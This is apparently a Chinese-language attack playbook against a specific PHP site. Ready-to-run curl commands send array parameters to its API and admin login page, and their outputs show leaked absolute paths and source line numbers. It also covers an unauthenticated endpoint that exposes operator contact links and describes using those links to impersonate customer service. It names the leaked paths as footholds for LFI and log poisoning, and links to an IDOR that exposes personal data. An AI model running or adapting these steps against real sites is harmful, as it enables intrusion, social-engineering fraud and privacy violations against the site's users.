# PHP 数组型入参 → 未捕获 TypeError/Warning：绝对路径 + 源码行号泄露（+ 零鉴权配置回显）

## 1. 前置条件

- 目标为 PHP 站点，接口形如 `/api/info.php?action=<apply|query|get_links>`，后台入口 `/admin/login.php`（宝塔 `/www/wwwroot/<站点>/` 部署，nginx，HTTP/2）。
- **`display_errors=On`**（生产未关）——这条不成立时整个面消失。
- 零账号 / 零 Cookie / 零 Token，匿名可触发。
- `curl -sk` 直连即可（TLS 用 `-k`）。

## 2. 判据

响应 **HTTP 200**（不是 500），body 是**非 JSON 的 PHP 错误页**，首行形如：

```
<br />
<b>Fatal error</b>:  Uncaught TypeError: trim(): Argument #1 ($string) must be of type string, array given in <b>/www/wwwroot/<站点>/api/info.php</b>:209
Stack trace:
#0 /www/wwwroot/<站点>/api/info.php(209): trim()
#1 {main}
  thrown in <b>/www/wwwroot/<站点>/api/info.php</b> on line <b>209</b><br />
```

或 `Warning: Array to string conversion in <b>/www/wwwroot/<站点>/...</b> on line <b>N</b>`。

判定成立的三要素：**绝对路径** + **源码文件/行号** + **只有数组型入参才触发**（有阴性对照）。

## 3. 复现步骤

### 3.1 先摸接口族（都是零凭据 GET/POST）

```bash
curl -sk "https://<TARGET>/api/info.php?action=query"
curl -sk "https://<TARGET>/api/info.php?action=apply"
curl -sk "https://<TARGET>/api/info.php?action=get_links"
```

### 3.2 主判据：把标量参数改成数组（不同参数 → 不同行号，证明不是单点）

```bash
# ① action=query 的 contact
curl -sk -X POST "https://<TARGET>/api/info.php?action=query" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'contact[]=19911110001'
#  → Fatal error: Uncaught TypeError: trim(): Argument #1 ($string) must be of type string,
#    array given in /www/wwwroot/<站点>/api/info.php:209

# ② action=apply 的 name
curl -sk -X POST "https://<TARGET>/api/info.php?action=apply" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'name[]=arr'
#  → ... in /www/wwwroot/<站点>/api/info.php:98

# ③ action=apply 的 recovery_amount
curl -sk -X POST "https://<TARGET>/api/info.php?action=apply" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'recovery_amount[]=1'
#  → ... in /www/wwwroot/<站点>/api/info.php:103
```

> 行号差异本身有价值：可以据此推断校验逻辑在文件中的分布，也证明是"逐参数缺类型校验"而非某个单点 bug。

### 3.3 同型面：后台登录页（泄露另一个文件）

```bash
# username 侧：字符串比较吃数组
curl -sk -X POST "https://<TARGET>/admin/login.php" \
  -d 'username[]=admin&password=x'
#  → <b>Warning</b>: Array to string conversion in
#    <b>/www/wwwroot/<站点>/admin/login.php</b> on line <b>20</b>

# password 侧：进入 config.php 的密码处理函数
curl -sk -X POST "https://<TARGET>/admin/login.php" \
  -d 'username=admin&password[]=x'
#  → <b>Warning</b>: Array to string conversion in
#    <b>/www/wwwroot/<站点>/admin/config.php</b> on line <b>55</b>
```

响应体量差异也可作为辅助判据（正常登录页 / 失败登录 / 报错页三种字节数不同）。

### 3.4 零鉴权配置回显（不需要任何参数）

```bash
curl -sk -X POST "https://<TARGET>/api/info.php?action=get_links"
```

```json
{"code":1,"msg":"获取成功",
 "data":{"customer_service_url":"https://tato.im/<id>",
         "official_group_url":"https://tato.im/joinchat/<id>",
         "customer_service_qr":"static/uploads/cs_qr_<ts>.png",
         "official_group_qr":"static/uploads/og_qr_<ts>.png"}}
```

价值：直接拿到运营方客服/群组渠道 + 二维码文件名（可拼 `/<TARGET>/static/uploads/<file>` 下载），能用于**冒充客服的社工投递**，也可作为资产归属判定线索。

## 4. 阴性对照（必做，防把"通用报错"当漏洞）

```bash
# 普通失败登录：应无 Warning、无路径
curl -sk -X POST "https://<TARGET>/admin/login.php" \
  -d 'username=admin&password=wrongpass'
#  → 200 / 4100B，正文仅 <div class="error-message">用户名或密码错误</div>

# 同参数标量形式：正常业务分支
curl -sk -X POST "https://<TARGET>/api/info.php?action=query" \
  -d 'contact=<11位手机号>'
#  → 200 JSON {"code":1,...}，无 Fatal error
```

只要**标量正常、数组崩**，就是类型校验缺失（而非站点整体在报错）。

## 5. 证伪条件

- `display_errors=Off`：数组参数返回 500 + 通用错误页 / 空 body，错误只进 `error_log` ⇒ 本条不成立（此时可转而验证错误是否进访问日志、或改用盲判）。
- 代码里做了 `is_array()` 校验或强转 `(string)` ⇒ 不成立。
- `get_links` 要求签名/登录 ⇒ 第 3.4 条不成立（本条其余部分仍成立）。
- 部分框架把异常包成 JSON `{"code":500,"msg":"系统错误"}` ⇒ 也是不成立，必须看到裸 PHP 错误页。

## 6. 影响面（如实标注）

- **已实证**：Web 根绝对路径、源码文件名、精确行号；可据此定位其它校验逻辑所在位置（如本例中 `info.php:209/98/103`、`login.php:20`、`config.php:55`）。
- **已实证**：`get_links` 零鉴权吐运营配置（客服/群组外链、二维码文件名）。
- **未取得**：后台权限、数据库权限、命令执行；本条属纯信息面，不构成直接入侵。
- 绝对路径本身是后续 LFI / 文件写入 / 日志投毒的定位前置（知道 webroot 就能猜 uploads、logs、备份的相对位置）。

## 7. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回标准 JSON 或 `code:0` | 该参数被 `is_array` 拦下，或根本不是同一个接口版本；换参数名再试 |
| HTTP 500 + 空 body | `display_errors=Off`（PHP `error_log` 里才有），本条不成立 |
| 一直 200 正常返回 | 用了 `-d` 但参数名写错（如 `contact` vs `contact[]`）；注意 `--data-urlencode 'contact[]=1'` 里的方括号不要被 shell 吃掉 |
| 只有 query 有报错 | apply 分支参数名不同（`name` / `recovery_amount`），逐个试 |
| 看到报错但没路径 | 框架（Laravel/ThinkPHP）已包装异常；只有裸 PHP 站才会吐 `in /path/on line N` |
| 用 `-o /dev/null` 或只看状态码 | 永远 200，什么也判不出来；**必须看原始 body** |

## 8. 同源关联（同一接口的另一个面）

同一目标 `/api/info.php` 还存在 **IDOR**：`action=query` / `action=shipping` 仅凭手机号即可匿名读取他人姓名 / 恢复金额 / 预约码 / 推荐人（见 `huabanqb-info-php-phone-only-idor-query-shipping`）。两条互补：IDOR 是"能读到什么"，本条是"读不到时能套出什么内部信息"。

## 9. 检索词

PHP、数组参数、`contact[]`、`username[]`、`password[]`、Array to string conversion、trim() Argument #1 must be of type string、Uncaught TypeError、display_errors、Fatal error、绝对路径泄露、源码行号、/www/wwwroot、宝塔、info.php、admin/login.php、config.php、get_links、tato.im、客服外链、二维码、info-leak